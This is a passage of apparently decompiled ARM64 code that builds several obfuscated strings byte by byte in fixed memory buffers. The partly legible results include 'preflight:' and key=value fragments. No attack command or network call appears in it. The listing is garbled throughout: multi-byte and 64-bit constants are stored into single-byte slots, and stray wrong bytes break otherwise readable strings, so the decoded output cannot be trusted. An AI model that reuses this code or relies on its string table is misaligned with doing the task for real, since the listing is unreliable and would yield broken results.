    /* 0x1013d3664: bfxil w1, w12, #0, #7 */
    *(uint8_t *)(0x101fa1ee0 + 0x69) = 0x80 & ~ 0x5a;  /* 0x1013d366c */
    *(uint8_t *)(0x101fa1ee0 + 0x6a) = 0x37;  /* 0x1013d3684 */
    *(uint8_t *)(0x101fa1ee0 + 0x6b) = 0xc5 | (0x3a & ~ 0xfd);  /* 0x1013d369c */
    *(uint8_t *)(0x101fa1ee0 + 0x6c) = 0x78;  /* 0x1013d36ac */
    *(uint8_t *)(0x101fa1ee0 + 0x6d) = 0x20;  /* 0x1013d36bc */
    *(uint8_t *)(0x101fa1ee0 + 0x6e) = (0x5 & ~ 0x20) | 0x20;  /* 0x1013d36d8 */
    *(uint8_t *)(0x101fa1ee0 + 0x6f) = (0x42 & ~ 0xd9) | 0x99 ^ 0xab;  /* 0x1013d3700 */
    *(uint8_t *)(0x101fa1ee0 + 0x70) = 0x78;  /* 0x1013d3714 */
    *(uint8_t *)(0x101fa1ee0 + 0x71) = 0xc7;  /* 0x1013d3730 */
    *(uint8_t *)(0x101fa1ee0 + 0x72) = 0x20;  /* 0x1013d3740 */
    *(uint8_t *)(0x101fa1ee0 + 0x73) = 0x3d;  /* 0x1013d3754 */
    /* 0x1013d3760: bfxil w1, w2, #0, #5 */
    *(uint8_t *)(0x101fa1ee0 + 0x74) = 0x2f;  /* 0x1013d3764 */
    *(uint8_t *)(0x101fa1ee0 + 0x75) = 0x45 | (0xb2 & ~ 0x75);  /* 0x1013d3780 */
    *(uint8_t *)(0x101fa1ee0 + 0x76) = 0x78;  /* 0x1013d3794 */
    *(uint8_t *)(0x101fa1ee0 + 0x77) = 0x20;  /* 0x1013d37a8 */
    *(uint8_t *)(0x101fa1ee0 + 0x78) = 0x65;  /* 0x1013d37b8 */
    *(uint8_t *)(0x101fa1ee0 + 0x79) = 0x7d;  /* 0x1013d37d0 */
    *(uint8_t *)(0x101fa1ee0 + 0x7a) = 0xbbbbbb70;  /* 0x1013d37dc */
    *(uint8_t *)(0x101fa1ee0 + 0x7b) = 0x65;  /* 0x1013d37ec */
    *(uint8_t *)(0x101fa1ee0 + 0x7c) = 0x9d & (0x6e | ~ 0xd);  /* 0x1013d380c */
    *(uint8_t *)(0x101fa1ee0 + 0x7d) = 0x74;  /* 0x1013d3818 */
    *(uint8_t *)(0x101fa1ee0 + 0x7e) = 0x65;  /* 0x1013d3828 */
    *(uint8_t *)(0x101fa1ee0 + 0x7f) = 0x64;  /* 0x1013d3834 */
    *(uint8_t *)(0x101fa1ee0 + 0x80) = 0x3f;  /* 0x1013d3848 */
    *(uint8_t *)(0x101fa1ee0 + 0x81) = (0x9a & ~ 0xd4) | 0x44 ^ 0x6b;  /* 0x1013d3868 */
    *(uint8_t *)(0x101fa1ee0 + 0x82) = (0xe6 & ~ 0xc6) | 0x0 ^ 0x10;  /* 0x1013d3880 */
    *(uint8_t *)(0x101fa1ee0 + 0x83) = 0x3d;  /* 0x1013d3898 */
    *(uint8_t *)(0x101fa1ee0 + 0x84) = (0x63 & ~ 0x1b) | 0x18;  /* 0x1013d38b4 */
    *(uint8_t *)(0x101fa1ee0 + 0x85) = 0x20;  /* 0x1013d38c0 */
    *(uint8_t *)(0x101fa1ee0 + 0x86) = 0xff & (0x58 | ~ 0x7d);  /* 0x1013d38e0 */
    *(uint8_t *)(0x101fa1ee0 + 0x87) = 0x30;  /* 0x1013d38ec */
    *(uint8_t *)(0x101fa1ee0 + 0x88) = (0xe2 & ~ 0xda) | 0x18;  /* 0x1013d3908 */
    *(uint8_t *)(0x101fa1ee0 + 0x89) = 0x78;  /* 0x1013d3918 */
    *(uint8_t *)(0x101fa1ee0 + 0x8a) = 0xffffffffffffffef;  /* 0x1013d392c */
    *(uint8_t *)(0x101fa1ee0 + 0x8b) = 0xffffff25;  /* 0x1013d3938 */
    *(uint8_t *)(0x101fa1ee0 + 0x8c) = 0xc2 | (0x1d & ~ 0xd2);  /* 0x1013d3954 */
    *(uint8_t *)(0x101fa1ee0 + 0x8d) = (0xe2 & ~ 0xda) | 0x18;  /* 0x1013d396c */
    *(uint8_t *)(0x101fa1ee0 + 0x8e) = 0x97;  /* 0x1013d3984 */
    *(uint8_t *)(0x101fa1ee0 + 0x8f) = (0xc & ~ 0x42) | 0x42 ^ 0x44444444;  /* 0x1013d39a0 */
    *(uint8_t *)(0x101fa1ee0 + 0x90) = 0x0;  /* 0x1013d39ac */
    *(uint8_t *)(0x101fa1cc0) = 0x70;  /* 0x1013d39c8 */
    *(uint8_t *)(0x101fa1cc0 + 0x1) = 0xbe;  /* 0x1013d39e0 */
    *(uint8_t *)(0x101fa1cc0 + 0x2) = 0x67;  /* 0x1013d39f4 */
    *(uint8_t *)(0x101fa1cc0 + 0x3) = 0xffffff66;  /* 0x1013d3a00 */
    *(uint8_t *)(0x101fa1cc0 + 0x4) = (0xab & ~ 0xc7) | 0x44;  /* 0x1013d3a18 */
    *(uint8_t *)(0x101fa1cc0 + 0x5) = (0xe4 | ~ 0x72) & 0x7b;  /* 0x1013d3a38 */
    *(uint8_t *)(0x101fa1cc0 + 0x6) = 0x57;  /* 0x1013d3a54 */
    *(uint8_t *)(0x101fa1cc0 + 0x7) = 0x68;  /* 0x1013d3a60 */
    *(uint8_t *)(0x101fa1cc0 + 0x8) = 0x74;  /* 0x1013d3a70 */
    *(uint8_t *)(0x101fa1cc0 + 0x9) = 0x3b;  /* 0x1013d3a84 */
    *(uint8_t *)(0x101fa1cc0 + 0xa) = (0x90 & ~ 0xb0) | 0x20;  /* 0x1013d3aa4 */
    *(uint8_t *)(0x101fa1cc0 + 0xb) = 0x65;  /* 0x1013d3ab4 */
    *(uint8_t *)(0x101fa1cc0 + 0xc) = 0x6e;  /* 0x1013d3ac0 */
    *(uint8_t *)(0x101fa1cc0 + 0xd) = 0x76;  /* 0x1013d3ad8 */
    *(uint8_t *)(0x101fa1cc0 + 0xe) = 0x72;  /* 0x1013d3ae4 */
    *(uint8_t *)(0x101fa1cc0 + 0xf) = 0x79;  /* 0x1013d3af4 */
    *(uint8_t *)(0x101fa1cc0 + 0x10) = 0x5f;  /* 0x1013d3b08 */
    *(uint8_t *)(0x101fa1cc0 + 0x11) = (0x6b | ~ 0xe7) & 0xf7;  /* 0x1013d3b24 */
    *(uint8_t *)(0x101fa1cc0 + 0x12) = (0x57 & ~ 0xb8) | 0xa8 ^ 0x9b;  /* 0x1013d3b4c */
    *(uint8_t *)(0x101fa1cc0 + 0x13) = 0xa | (0xb5 & ~ 0x2b);  /* 0x1013d3b64 */
    *(uint8_t *)(0x101fa1cc0 + 0x14) = 0x72;  /* 0x1013d3b70 */
    *(uint8_t *)(0x101fa1cc0 + 0x15) = (0xba & ~ 0xce) | 0x44;  /* 0x1013d3b8c */
    *(uint8_t *)(0x101fa1cc0 + 0x16) = 0xffffffffffffffff;  /* 0x1013d3ba0 */
    *(uint8_t *)(0x101fa1cc0 + 0x17) = 0x6d;  /* 0x1013d3bb0 */
    *(uint8_t *)(0x101fa1cc0 + 0x18) = 0xffffff61;  /* 0x1013d3bbc */
    *(uint8_t *)(0x101fa1cc0 + 0x19) = 0xffffff70;  /* 0x1013d3bc8 */
    *(uint8_t *)(0x101fa1cc0 + 0x1a) = 0xffffff5f;  /* 0x1013d3bd4 */
    *(uint8_t *)(0x101fa1cc0 + 0x1b) = (0x14 | ~ 0x84) & 0xef;  /* 0x1013d3bf0 */
    *(uint8_t *)(0x101fa1cc0 + 0x1c) = 0x6b;  /* 0x1013d3bfc */
    *(uint8_t *)(0x101fa1cc0 + 0x1d) = 0x3d;  /* 0x1013d3c08 */
    *(uint8_t *)(0x101fa1cc0 + 0x1e) = 0x65;  /* 0x1013d3c1c */
    *(uint8_t *)(0x101fa1cc0 + 0x1f) = 0x64;  /* 0x1013d3c28 */
    *(uint8_t *)(0x101fa1cc0 + 0x20) = 0x2a;  /* 0x1013d3c40 */
    *(uint8_t *)(0x101fa1cc0 + 0x21) = (0x76 | ~ 0xec) & 0xed;  /* 0x1013d3c58 */
    *(uint8_t *)(0x101fa1cc0 + 0x22) = 0xf1 & (0x9e | ~ 0xf0);  /* 0x1013d3c78 */
    *(uint8_t *)(0x101fa1cc0 + 0x23) = (0x9e & ~ 0x81) | 0x1 ^ 0x6b;  /* 0x1013d3c90 */
    *(uint8_t *)(0x101fa1cc0 + 0x24) = 0x72;  /* 0x1013d3ca0 */
    *(uint8_t *)(0x101fa1cc0 + 0x25) = 0x79;  /* 0x1013d3cb0 */
    *(uint8_t *)(0x101fa1cc0 + 0x26) = 0x7f;  /* 0x1013d3cc4 */
    *(uint8_t *)(0x101fa1cc0 + 0x27) = 0x73;  /* 0x1013d3cd0 */
    *(uint8_t *)(0x101fa1cc0 + 0x28) = 0x7c;  /* 0x1013d3ce4 */
    *(uint8_t *)(0x101fa1cc0 + 0x29) = 0x61;  /* 0x1013d3cf0 */
    *(uint8_t *)(0x101fa1cc0 + 0x2a) = 0x72;  /* 0x1013d3d00 */
    *(uint8_t *)(0x101fa1cc0 + 0x2b) = 0x74;  /* 0x1013d3d10 */
    *(uint8_t *)(0x101fa1cc0 + 0x2c) = 0x0 | (0xaf & ~ 0xf);  /* 0x1013d3d30 */
    *(uint8_t *)(0x101fa1cc0 + 0x2d) = (0x86 & ~ 0xf1) | 0x71;  /* 0x1013d3d54 */
    *(uint8_t *)(0x101fa1cc0 + 0x2e) = (0xde & ~ 0xeb) | 0x21 ^ 0x5a;  /* 0x1013d3d78 */
    *(uint8_t *)(0x101fa1cc0 + 0x2f) = 0xfa;  /* 0x1013d3d90 */
    *(uint8_t *)(0x101fa1cc0 + 0x30) = 0x64;  /* 0x1013d3d9c */
    *(uint8_t *)(0x101fa1cc0 + 0x31) = 0x3d;  /* 0x1013d3dac */
    *(uint8_t *)(0x101fa1cc0 + 0x32) = 0xffffff30;  /* 0x1013d3db8 */
    *(uint8_t *)(0x101fa1cc0 + 0x33) = 0x78;  /* 0x1013d3dc4 */
    *(uint8_t *)(0x101fa1cc0 + 0x34) = 0x75;  /* 0x1013d3dd8 */
    *(uint8_t *)(0x101fa1cc0 + 0x35) = 0x39;  /* 0x1013d3df0 */
    *(uint8_t *)(0x101fa1cc0 + 0x36) = 0xc5 | (0x1a & ~ 0xdd);  /* 0x1013d3e10 */
    *(uint8_t *)(0x101fa1cc0 + 0x37) = 0x7c;  /* 0x1013d3e24 */
    *(uint8_t *)(0x101fa1cc0 + 0x38) = (0x43 | ~ 0x9c) & 0xbc;  /* 0x1013d3e40 */
    *(uint8_t *)(0x101fa1cc0 + 0x39) = 0x67;  /* 0x1013d3e4c */
    *(uint8_t *)(0x101fa1cc0 + 0x3a) = 0xc | (0x93 & ~ 0xd);  /* 0x1013d3e70 */
    *(uint8_t *)(0x101fa1cc0 + 0x3b) = 0x64;  /* 0x1013d3e7c */
    *(uint8_t *)(0x101fa1cc0 + 0x3c) = 0x67;  /* 0x1013d3e88 */
    *(uint8_t *)(0x101fa1cc0 + 0x3d) = 0x75;  /* 0x1013d3ea0 */
    *(uint8_t *)(0x101fa1cc0 + 0x3e) = 0x7e;  /* 0x1013d3eb8 */
    *(uint8_t *)(0x101fa1cc0 + 0x3f) = 0x5f;  /* 0x1013d3ec4 */
    *(uint8_t *)(0x101fa1cc0 + 0x40) = 0x72;  /* 0x1013d3ed8 */
    *(uint8_t *)(0x101fa1cc0 + 0x41) = 0x61;  /* 0x1013d3ee4 */
    *(uint8_t *)(0x101fa1cc0 + 0x42) = (0x3c & ~ 0x4b) | 0x43 ^ 0x10;  /* 0x1013d3f00 */
    *(uint8_t *)(0x101fa1cc0 + 0x43) = 0xaaaaaa65;  /* 0x1013d3f0c */
    *(uint8_t *)(0x101fa1cc0 + 0x44) = 0x5f;  /* 0x1013d3f1c */
    *(uint8_t *)(0x101fa1cc0 + 0x45) = (0x2d & ~ 0x40) | 0x40;  /* 0x1013d3f38 */
    *(uint8_t *)(0x101fa1cc0 + 0x46) = (0xac & ~ 0xcd) | 0x41;  /* 0x1013d3f54 */
    *(uint8_t *)(0x101fa1cc0 + 0x47) = 0x70;  /* 0x1013d3f60 */
    *(uint8_t *)(0x101fa1cc0 + 0x48) = 0x5f;  /* 0x1013d3f70 */
    *(uint8_t *)(0x101fa1cc0 + 0x49) = 0x6f;  /* 0x1013d3f78 */
    *(uint8_t *)(0x101fa1cc0 + 0x4a) = 0x6b;  /* 0x1013d3f88 */
    *(uint8_t *)(0x101fa1cc0 + 0x4b) = 0x3d;  /* 0x1013d3f98 */
    *(uint8_t *)(0x101fa1cc0 + 0x4c) = (0xd6 & ~ 0xf3) | 0x21;  /* 0x1013d3fb4 */
    *(uint8_t *)(0x101fa1cc0 + 0x4d) = 0x7e;  /* 0x1013d3fcc */
    *(uint8_t *)(0x101fa1cc0 + 0x4e) = 0x57;  /* 0x1013d3fe4 */
    *(uint8_t *)(0x101fa1cc0 + 0x4f) = 0x67;  /* 0x1013d3ff0 */
    *(uint8_t *)(0x101fa1cc0 + 0x50) = 0x61;  /* 0x1013d4000 */
    *(uint8_t *)(0x101fa1cc0 + 0x51) = 0x11111164;  /* 0x1013d400c */
    *(uint8_t *)(0x101fa1cc0 + 0x52) = (0x9b | ~ 0x3) & 0x67;  /* 0x1013d4020 */
    *(uint8_t *)(0x101fa1cc0 + 0x53) = 0xfffffffffffffffd;  /* 0x1013d4034 */
    *(uint8_t *)(0x101fa1cc0 + 0x54) = (0x6b & ~ 0x1f) | 0x14;  /* 0x1013d4048 */
    *(uint8_t *)(0x101fa1cc0 + 0x55) = (0x25 & ~ 0x7a) | 0x5a;  /* 0x1013d405c */
    *(uint8_t *)(0x101fa1cc0 + 0x56) = (0x6c & ~ 0x8) | 0x0 ^ 0x14;  /* 0x1013d4078 */
    *(uint8_t *)(0x101fa1cc0 + 0x57) = 0x77777761;  /* 0x1013d4084 */
    *(uint8_t *)(0x101fa1cc0 + 0x58) = 0x67;  /* 0x1013d4094 */
    *(uint8_t *)(0x101fa1cc0 + 0x59) = 0x65;  /* 0x1013d40a4 */
    *(uint8_t *)(0x101fa1cc0 + 0x5a) = 0xffffff5f;  /* 0x1013d40b0 */
    *(uint8_t *)(0x101fa1cc0 + 0x5b) = 0x77;  /* 0x1013d40c4 */
    *(uint8_t *)(0x101fa1cc0 + 0x5c) = 0x6f;  /* 0x1013d40d0 */
    *(uint8_t *)(0x101fa1cc0 + 0x5d) = 0x7e;  /* 0x1013d40e4 */
    *(uint8_t *)(0x101fa1cc0 + 0x5e) = 0x64;  /* 0x1013d40f0 */
    *(uint8_t *)(0x101fa1cc0 + 0x5f) = 0x3d;  /* 0x1013d4104 */
    *(uint8_t *)(0x101fa1cc0 + 0x60) = 0x30;  /* 0x1013d4114 */
    *(uint8_t *)(0x101fa1cc0 + 0x61) = (0x50 & ~ 0x28) | 0x28;  /* 0x1013d4128 */
    *(uint8_t *)(0x101fa1cc0 + 0x62) = 0x5;  /* 0x1013d4144 */
    *(uint8_t *)(0x101fa1cc0 + 0x63) = 0xc3;  /* 0x1013d415c */
    *(uint8_t *)(0x101fa1cc0 + 0x64) = 0xffffff38;  /* 0x1013d4168 */
    *(uint8_t *)(0x101fa1cc0 + 0x65) = 0x78;  /* 0x1013d4174 */
    *(uint8_t *)(0x101fa1cc0 + 0x66) = 0xa;  /* 0x1013d4184 */
    *(uint8_t *)(0x101fa1cc0 + 0x67) = 0x0;  /* 0x1013d4194 */
    *(uint8_t *)(0x101fa1970) = 0xf;  /* 0x1013d41c0 */
    *(uint8_t *)(0x101fa1970 + 0x1) = 0x72;  /* 0x1013d41cc */
    *(uint8_t *)(0x101fa1970 + 0x2) = 0xbbbbbb65;  /* 0x1013d41d8 */
    *(uint8_t *)(0x101fa1970 + 0x3) = 0x66;  /* 0x1013d41e4 */
    *(uint8_t *)(0x101fa1970 + 0x4) = 0x6c;  /* 0x1013d41f4 */
    *(uint8_t *)(0x101fa1970 + 0x5) = 0x69;  /* 0x1013d420c */
    *(uint8_t *)(0x101fa1970 + 0x6) = 0x6f;  /* 0x1013d4220 */
    *(uint8_t *)(0x101fa1970 + 0x7) = 0x68;  /* 0x1013d422c */
    *(uint8_t *)(0x101fa1970 + 0x8) = 0x74;  /* 0x1013d423c */
    *(uint8_t *)(0x101fa1970 + 0x9) = 0x3a;  /* 0x1013d4250 */
    *(uint8_t *)(0x101fa1970 + 0xa) = 0x20;  /* 0x1013d426c */
    *(uint8_t *)(0x101fa1970 + 0xb) = (0x21 & ~ 0x5c) | 0x5c ^ 0xb;  /* 0x1013d4280 */
    *(uint8_t *)(0x101fa1970 + 0xc) = 0x6d;  /* 0x1013d4298 */
    *(uint8_t *)(0x101fa1970 + 0xd) = 0x6d;  /* 0x1013d42a8 */
    *(uint8_t *)(0x101fa1970 + 0xe) = (0x73 & ~ 0x53) | 0x0 ^ 0x41;  /* 0x1013d42c8 */
    *(uint8_t *)(0x101fa1970 + 0xf) = (0xa8 & ~ 0xc6) | 0x46 ^ 0x1e;  /* 0x1013d42e8 */
    *(uint8_t *)(0x101fa1970 + 0x10) = 0x5f;  /* 0x1013d4308 */
    *(uint8_t *)(0x101fa1970 + 0x11) = (0x1e & ~ 0x77) | 0x61;  /* 0x1013d4320 */
    *(uint8_t *)(0x101fa1970 + 0x12) = (0x3a | ~ 0xb1) & 0xf5;  /* 0x1013d4330 */
    *(uint8_t *)(0x101fa1970 + 0x13) = 0x65;  /* 0x1013d433c */
    *(uint8_t *)(0x101fa1970 + 0x14) = 0x72;  /* 0x1013d4350 */
    *(uint8_t *)(0x101fa1970 + 0x15) = 0xe0;  /* 0x1013d436c */
    /* 0x1013d4374: bfxil w11, w12, #0, #3 */
    *(uint8_t *)(0x101fa1970 + 0x16) = 0x61;  /* 0x1013d4380 */
    *(uint8_t *)(0x101fa1970 + 0x17) = 0x78;  /* 0x1013d438c */
    *(uint8_t *)(0x101fa1970 + 0x18) = 0x88888863;  /* 0x1013d4398 */
    *(uint8_t *)(0x101fa1970 + 0x19) = 0xffffffffffffffe7;  /* 0x1013d43b0 */
    *(uint8_t *)(0x101fa1970 + 0x1a) = 0x77;  /* 0x1013d43cc */
    *(uint8_t *)(0x101fa1970 + 0x1b) = 0x3 | (0xdc & ~ 0x57);  /* 0x1013d43e8 */
    *(uint8_t *)(0x101fa1970 + 0x1c) = 0x69;  /* 0x1013d43f4 */
    *(uint8_t *)(0x101fa1970 + 0x1d) = 0x7f;  /* 0x1013d4410 */
    *(uint8_t *)(0x101fa1970 + 0x1e) = 0x6e;  /* 0x1013d4420 */
    *(uint8_t *)(0x101fa1970 + 0x1f) = 0x20;  /* 0x1013d442c */
    *(uint8_t *)(0x101fa1970 + 0x20) = 0x6e;  /* 0x1013d4448 */
    *(uint8_t *)(0x101fa1970 + 0x21) = 0x90;  /* 0x1013d4468 */
    *(uint8_t *)(0x101fa1970 + 0x22) = 0x7f;  /* 0x1013d4480 */
    *(uint8_t *)(0x101fa1970 + 0x23) = (0x10 & ~ 0x3a) | 0x2a ^ 0x4f;  /* 0x1013d4490 */
    *(uint8_t *)(0x101fa1970 + 0x24) = 0x7f;  /* 0x1013d44a8 */
    *(uint8_t *)(0x101fa1970 + 0x25) = 0x25;  /* 0x1013d44b4 */
    *(uint8_t *)(0x101fa1970 + 0x26) = 0x40;  /* 0x1013d44c0 */
    *(uint8_t *)(0x101fa1970 + 0x27) = 0x31;  /* 0x1013d44d4 */
    *(uint8_t *)(0x101fa1970 + 0x28) = 0x72;  /* 0x1013d44e4 */
    *(uint8_t *)(0x101fa1970 + 0x29) = 0x65;  /* 0x1013d44f4 */
    *(uint8_t *)(0x101fa1970 + 0x2a) = 0xfffffffffffffff1;  /* 0x1013d4508 */
    *(uint8_t *)(0x101fa1970 + 0x2b) = 0xcc & (0xb7 | ~ 0xc4);  /* 0x1013d4528 */
    *(uint8_t *)(0x101fa1970 + 0x2c) = 0x6f;  /* 0x1013d4544 */
    *(uint8_t *)(0x101fa1970 + 0x2d) = (0x45 | ~ 0xd4) & 0xfe;  /* 0x1013d4560 */
    *(uint8_t *)(0x101fa1970 + 0x2e) = 0x3d;  /* 0x1013d4570 */
    *(uint8_t *)(0x101fa1970 + 0x2f) = (0xa3 & ~ 0x86) | 0x4;  /* 0x1013d458c */
    *(uint8_t *)(0x101fa1970 + 0x30) = (0x72 & ~ 0xb2) | 0x80 ^ 0x80;  /* 0x1013d45ac */
    *(uint8_t *)(0x101fa1970 + 0x31) = 0x5a;  /* 0x1013d45c0 */
    *(uint8_t *)(0x101fa1970 + 0x32) = 0x0;  /* 0x1013d45d0 */
    *(uint8_t *)(0x101fa1af0) = 0xeeeeee70;  /* 0x1013d45ec */
    *(uint8_t *)(0x101fa1af0 + 0x1) = (0x27 | ~ 0xaa) & 0xfa;  /* 0x1013d4610 */
    *(uint8_t *)(0x101fa1af0 + 0x2) = 0x65;  /* 0x1013d4620 */
    *(uint8_t *)(0x101fa1af0 + 0x3) = 0x95;  /* 0x1013d4634 */
    *(uint8_t *)(0x101fa1af0 + 0x4) = 0x6c;  /* 0x1013d4644 */
    *(uint8_t *)(0x101fa1af0 + 0x5) = 0x69;  /* 0x1013d4654 */
    *(uint8_t *)(0x101fa1af0 + 0x6) = 0x67;  /* 0x1013d4664 */
    *(uint8_t *)(0x101fa1af0 + 0x7) = 0x68;  /* 0x1013d4670 */
    *(uint8_t *)(0x101fa1af0 + 0x8) = 0x74;  /* 0x1013d468c */
    *(uint8_t *)(0x101fa1af0 + 0x9) = 0xf7 & (0x4c | ~ 0x76);  /* 0x1013d46b0 */
    *(uint8_t *)(0x101fa1af0 + 0xa) = (0x4d & ~ 0x6d) | 0x20;  /* 0x1013d46cc */
    *(uint8_t *)(0x101fa1af0 + 0xb) = (0xac & ~ 0xcb) | 0x43;  /* 0x1013d46d8 */
    *(uint8_t *)(0x101fa1af0 + 0xc) = 0x61;  /* 0x1013d46e4 */
    *(uint8_t *)(0x101fa1af0 + 0xd) = 0x7d;  /* 0x1013d46f8 */
    *(uint8_t *)(0x101fa1af0 + 0xe) = 0x67;  /* 0x1013d4704 */
    *(uint8_t *)(0x101fa1af0 + 0xf) = 0x65;  /* 0x1013d4710 */
    *(uint8_t *)(0x101fa1af0 + 0x10) = 0x74;  /* 0x1013d4728 */
    *(uint8_t *)(0x101fa1af0 + 0x11) = 0x5f;  /* 0x1013d4738 */
    *(uint8_t *)(0x101fa1af0 + 0x12) = 0x70;  /* 0x1013d4748 */
    *(uint8_t *)(0x101fa1af0 + 0x13) = 0x5e;  /* 0x1013d475c */
    *(uint8_t *)(0x101fa1af0 + 0x14) = 0x67;  /* 0x1013d4768 */
    *(uint8_t *)(0x101fa1af0 + 0x15) = 0x6f;  /* 0x1013d4780 */
    *(uint8_t *)(0x101fa1af0 + 0x16) = 0x3f;  /* 0x1013d479c */
    *(uint8_t *)(0x101fa1af0 + 0x17) = (0x24 | ~ 0xb6) & 0xff;  /* 0x1013d47b8 */
    *(uint8_t *)(0x101fa1af0 + 0x18) = (0x15 & ~ 0x74) | 0x60;  /* 0x1013d47d4 */
    *(uint8_t *)(0x101fa1af0 + 0x19) = 0x8e | (0x21 & ~ 0xae);  /* 0x1013d47ec */
    *(uint8_t *)(0x101fa1af0 + 0x1a) = 0x7f;  /* 0x1013d4804 */
    *(uint8_t *)(0x101fa1af0 + 0x1b) = 0xffffff65;  /* 0x1013d4810 */
    *(uint8_t *)(0x101fa1af0 + 0x1c) = 0x78;  /* 0x1013d4824 */
    *(uint8_t *)(0x101fa1af0 + 0x1d) = (0x75 & ~ 0x16) | 0x2;  /* 0x1013d484c */
    *(uint8_t *)(0x101fa1af0 + 0x1e) = (0x67 & ~ 0x2) | 0x0;  /* 0x1013d4868 */
    *(uint8_t *)(0x101fa1af0 + 0x1f) = (0x59 & ~ 0x29) | 0x20;  /* 0x1013d4878 */
    *(uint8_t *)(0x101fa1af0 + 0x20) = (0x1a & ~ 0x6e) | 0x64;  /* 0x1013d4894 */
    *(uint8_t *)(0x101fa1af0 + 0x21) = 0x69;  /* 0x1013d48a4 */
    *(uint8_t *)(0x101fa1af0 + 0x22) = 0x6f;  /* 0x1013d48b4 */
    *(uint8_t *)(0x101fa1af0 + 0x23) = 0x6e;  /* 0x1013d48c0 */
    *(uint8_t *)(0x101fa1af0 + 0x24) = 0x20;  /* 0x1013d48d0 */
    *(uint8_t *)(0x101fa1af0 + 0x25) = 0x6e;  /* 0x1013d48dc */
    *(uint8_t *)(0x101fa1af0 + 0x26) = 0xbf & (0xce | ~ 0xaf);  /* 0x1013d48f8 */
    *(uint8_t *)(0x101fa1af0 + 0x27) = (0x95 & ~ 0xf8) | 0x68;  /* 0x1013d4910 */
    *(uint8_t *)(0x101fa1af0 + 0x28) = 0x8a;  /* 0x1013d4928 */
    *(uint8_t *)(0x101fa1af0 + 0x29) = 0x3d;  /* 0x1013d4938 */
    *(uint8_t *)(0x101fa1af0 + 0x2a) = 0x25;  /* 0x1013d4948 */
    *(uint8_t *)(0x101fa1af0 + 0x2b) = (0x43 & ~ 0x3) | 0x0;  /* 0x1013d4960 */
    *(uint8_t *)(0x101fa1af0 + 0x2c) = 0xfffffffffffffffd;  /* 0x1013d4980 */
    *(uint8_t *)(0x101fa1af0 + 0x2d) = 0x76;  /* 0x1013d4994 */
    *(uint8_t *)(0x101fa1af0 + 0x2e) = 0x8 | (0xd2 & ~ 0x48);  /* 0x1013d49a8 */
    *(uint8_t *)(0x101fa1af0 + 0x2f) = 0x61;  /* 0x1013d49b8 */
    *(uint8_t *)(0x101fa1af0 + 0x30) = 0x7b;  /* 0x1013d49d0 */
    *(uint8_t *)(0x101fa1af0 + 0x31) = (0x34 & ~ 0x5b) | 0x4b;  /* 0x1013d49ec */
    *(uint8_t *)(0x101fa1af0 + 0x32) = (0x6e | ~ 0xff) & 0xff;  /* 0x1013d4a0c */
    *(uint8_t *)(0x101fa1af0 + 0x33) = (0xab & ~ 0x96) | 0x14;  /* 0x1013d4a28 */
    *(uint8_t *)(0x101fa1af0 + 0x34) = (0x7e & ~ 0xb) | 0x1 ^ 0x50;  /* 0x1013d4a44 */
    *(uint8_t *)(0x101fa1af0 + 0x35) = (0x4c & ~ 0xc) | 0x0;  /* 0x1013d4a58 */
    *(uint8_t *)(0x101fa1af0 + 0x36) = 0x2e;  /* 0x1013d4a70 */
    *(uint8_t *)(0x101fa1af0 + 0x37) = 0x30;  /* 0x1013d4a84 */
    *(uint8_t *)(0x101fa1df0) = 0x70;  /* 0x1013d4aa4 */
    *(uint8_t *)(0x101fa1df0 + 0x1) = 0xdddddd72;  /* 0x1013d4ab0 */
    *(uint8_t *)(0x101fa1df0 + 0x2) = (0x9 | ~ 0x93) & 0xf7;  /* 0x1013d4ac8 */
    *(uint8_t *)(0x101fa1df0 + 0x3) = (0x4d & ~ 0x2b) | 0x22;  /* 0x1013d4ae0 */
    *(uint8_t *)(0x101fa1df0 + 0x4) = 0x6c;  /* 0x1013d4af4 */
    *(uint8_t *)(0x101fa1df0 + 0x5) = 0x69;  /* 0x1013d4b00 */
    *(uint8_t *)(0x101fa1df0 + 0x6) = 0x67;  /* 0x1013d4b14 */
    *(uint8_t *)(0x101fa1df0 + 0x7) = 0x98;  /* 0x1013d4b2c */
    *(uint8_t *)(0x101fa1df0 + 0x8) = 0xf3;  /* 0x1013d4b44 */
    *(uint8_t *)(0x101fa1df0 + 0x9) = 0x3a;  /* 0x1013d4b58 */
    *(uint8_t *)(0x101fa1df0 + 0xa) = 0x0;  /* 0x1013d4b6c */
    *(uint8_t *)(0x101fa1df0 + 0xb) = 0x73;  /* 0x1013d4b80 */
    *(uint8_t *)(0x101fa1df0 + 0xc) = 0x65;  /* 0x1013d4b8c */
    *(uint8_t *)(0x101fa1df0 + 0xd) = (0x48 & ~ 0x8f) | 0x87 ^ 0xaaaaaaaa;  /* 0x1013d4ba4 */
    /* 0x1013d4bb0: bfxil w10, w11, #0, #6 */
    *(uint8_t *)(0x101fa1df0 + 0xe) = 0x50;  /* 0x1013d4bb4 */
    *(uint8_t *)(0x101fa1df0 + 0xf) = 0x2 | (0xa9 & ~ 0x22);  /* 0x1013d4bd8 */
    *(uint8_t *)(0x101fa1df0 + 0x10) = 0x65;  /* 0x1013d4be8 */
    *(uint8_t *)(0x101fa1df0 + 0x11) = 0xa;  /* 0x1013d4bfc */
    *(uint8_t *)(0x101fa1df0 + 0x12) = 0x72;  /* 0x1013d4c0c */
    *(uint8_t *)(0x101fa1df0 + 0x13) = 0x65;  /* 0x1013d4c18 */
    *(uint8_t *)(0x101fa1df0 + 0x14) = 0x61;  /* 0x1013d4c24 */
    *(uint8_t *)(0x101fa1df0 + 0x15) = 0xcccccc64;  /* 0x1013d4c30 */
    *(uint8_t *)(0x101fa1df0 + 0x16) = 0x5f;  /* 0x1013d4c48 */
    *(uint8_t *)(0x101fa1df0 + 0x17) = 0x65;  /* 0x1013d4c58 */
    *(uint8_t *)(0x101fa1df0 + 0x18) = 0xffffff78;  /* 0x1013d4c64 */
    *(uint8_t *)(0x101fa1df0 + 0x19) = 0x63;  /* 0x1013d4c78 */
    *(uint8_t *)(0x101fa1df0 + 0x1a) = 0x77;  /* 0x1013d4c90 */
    *(uint8_t *)(0x101fa1df0 + 0x1b) = 0x70;  /* 0x1013d4c9c */
    *(uint8_t *)(0x101fa1df0 + 0x1c) = 0x76;  /* 0x1013d4cb0 */
    *(uint8_t *)(0x101fa1df0 + 0x1d) = 0x69;  /* 0x1013d4cbc */
    *(uint8_t *)(0x101fa1df0 + 0x1e) = 0x6f;  /* 0x1013d4ccc */
    *(uint8_t *)(0x101fa1df0 + 0x1f) = 0x6e;  /* 0x1013d4ce0 */
